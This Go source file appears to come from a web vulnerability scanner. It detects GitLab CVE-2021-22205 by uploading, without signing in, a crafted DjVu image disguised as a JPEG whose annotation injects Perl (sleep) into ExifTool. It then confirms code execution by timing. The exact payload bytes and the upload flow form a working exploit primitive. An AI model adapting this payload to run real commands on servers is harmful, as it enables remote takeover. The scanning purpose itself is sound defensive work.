package apps

import (
	"bytes"
	"context"
	"fmt"
	"mime/multipart"
	"net/http"
	"net/textproto"
	"net/url"
	"regexp"
	"strings"
	"time"

	"github.com/adcaudill/yawast2/internal/engine"
	"github.com/adcaudill/yawast2/internal/httpx"
	"github.com/adcaudill/yawast2/internal/inject"
	"github.com/adcaudill/yawast2/pkg/finding"
)

func init() { engine.Register(GitLab{}) }

const ruleGitLabExiftool = "app.gitlab.cve-2021-22205"

// gitlabDjVuHead is a one-pixel DjVu image (djvumake's) up to its ANTa
// (annotation) chunk, whose 51 bytes follow: gitlabDjVuAnnotation.
var gitlabDjVuHead = []byte("AT&TFORM\x00\x00\x00\x5dDJVUINFO\x00\x00\x00\x0a\x00\x01\x00\x01\x18\x00\x2c\x01\x16\x01" +
	"Sjbz\x00\x00\x00\x04\xbc\x73\x1b\xd7ANTa\x00\x00\x00\x33")

// gitlabDjVuAnnotation is the annotation: ExifTool before 12.24 reads its
// Copyright as a Perl string, and the backslash before the newline ends
// the string, so what follows runs as Perl: sleep, the seconds written
// in two places (the chunk's length stays 51).
const gitlabDjVuAnnotation = "(metadata\n\t(Copyright \"\\\n\" . sleep(%2d) . \\\n\" b \") )"

var gitlabCSRF = regexp.MustCompile(`<meta name="csrf-token" content="([^"]+)"`)

// GitLab checks GitLab for CVE-2021-22205 (11.9 through 13.8.7, 13.9.0
// through 13.9.5, 13.10.0 through 13.10.2): images uploaded to
// /uploads/user, without signing in, go to ExifTool, which runs Perl from
// a DjVu image's annotation (CVE-2021-22204). Anyone runs commands on the
// server (exploited widely, CISA KEV).
//
// On GitLab (its sign-in page and CSRF token), it uploads, as a .jpg, a
// one-pixel DjVu image whose annotation runs sleep(n): the answer delayed
// as asked (inject.ConfirmDelay: a 0 control, the delay doubled) means
// the Perl ran; a sleep(0) upload goes first, untimed (the first image
// loads ExifTool). Nothing is stored (the upload is refused after the
// metadata is read). 13.10.3 checks the image's type first.
type GitLab struct{}

func (GitLab) Meta() engine.Meta {
	return engine.Meta{
		ID:   "apps.gitlab",
		Name: "GitLab ExifTool code execution (CVE-2021-22205)",
		Description: "On GitLab, uploads to /uploads/user, without signing in, a DjVu image whose annotation runs " +
			"Perl's sleep(n) in ExifTool: the answer delayed as asked (confirmed with controls and the delay doubled) " +
			"means anyone runs commands on the server. Nothing is stored.",
		Phase:         engine.PhaseActive,
		Intrusiveness: engine.Safe,
		Tags:          []string{"apps", "gitlab", "ruby", "rce", "upload"},
		Rules:         []string{ruleGitLabExiftool},
	}
}

// gitlabDjVu is the image that sleeps secs seconds.
func gitlabDjVu(secs int) []byte {
	return append(append([]byte{}, gitlabDjVuHead...), fmt.Sprintf(gitlabDjVuAnnotation, secs)...)
}

func (GitLab) Run(ctx context.Context, env *engine.Env) error {
	signIn, err := env.HTTP.Get(ctx, env.Target.ResolveReference(&url.URL{Path: "/users/sign_in"}).String())
	if err != nil || signIn.Response.StatusCode != http.StatusOK || !strings.Contains(string(signIn.Body), "GitLab") {
		return nil
	}
	m := gitlabCSRF.FindSubmatch(signIn.Body)
	if m == nil {
		return nil
	}
	token := string(m[1])
	var cookies []string
	for _, c := range signIn.Response.Cookies() {
		cookies = append(cookies, c.Name+"="+c.Value)
	}
	upload := env.Target.ResolveReference(&url.URL{Path: "/uploads/user"}).String()
	name := "yw" + strings.ToLower(inject.Letters(8)) + ".jpg"
	var last *httpx.Exchange
	send := func(ctx context.Context, secs int) (time.Duration, error) {
		if secs > 99 {
			secs = 99
		}
		var body bytes.Buffer
		mw := multipart.NewWriter(&body)
		h := make(textproto.MIMEHeader)
		h.Set("Content-Disposition", `form-data; name="file"; filename="`+name+`"`)
		h.Set("Content-Type", "image/jpeg")
		part, err := mw.CreatePart(h)
		if err != nil {
			return 0, err
		}
		_, _ = part.Write(gitlabDjVu(secs))
		_ = mw.Close()
		req, err := http.NewRequestWithContext(ctx, http.MethodPost, upload, &body)
		if err != nil {
			return 0, err
		}
		req.Header.Set("Content-Type", mw.FormDataContentType())
		req.Header.Set("X-CSRF-Token", token)
		if len(cookies) > 0 {
			req.Header.Set("Cookie", strings.Join(cookies, "; "))
		}
		ex, err := env.HTTP.Do(req)
		if err != nil {
			return 0, err
		}
		last = ex
		return ex.Duration, nil
	}
	// One upload untimed first: the first image a process handles loads
	// ExifTool, slow enough to spoil a control.
	if _, err := send(ctx, 0); err != nil {
		return nil
	}
	res, ok, err := inject.ConfirmDelay(ctx, env.Settings.TimeDelay, send)
	if err != nil || !ok || last == nil {
		return nil
	}
	ev := last.Evidence()
	ev.Payload = fmt.Sprintf(gitlabDjVuAnnotation, res.Seconds)
	ev.Related = append(ev.Related, signIn.Exchange("The sign-in page, for its CSRF token"))
	ev.Data = map[string]string{"timings": fmt.Sprint(res.Observed),
		"shown": fmt.Sprintf("a DjVu image uploaded to /uploads/user without signing in, its annotation running Perl's sleep(n), "+
			"delayed the answer as asked (%v, with controls and the delay doubled): ExifTool ran the Perl", res.Observed)}
	env.Emit(finding.Finding{RuleID: ruleGitLabExiftool, Confidence: finding.ConfidenceFirm,
		Location: finding.Location{URL: upload, Method: http.MethodPost, Parameter: "file", ParameterIn: "body-multipart"},
		Evidence: ev})
	return nil
}
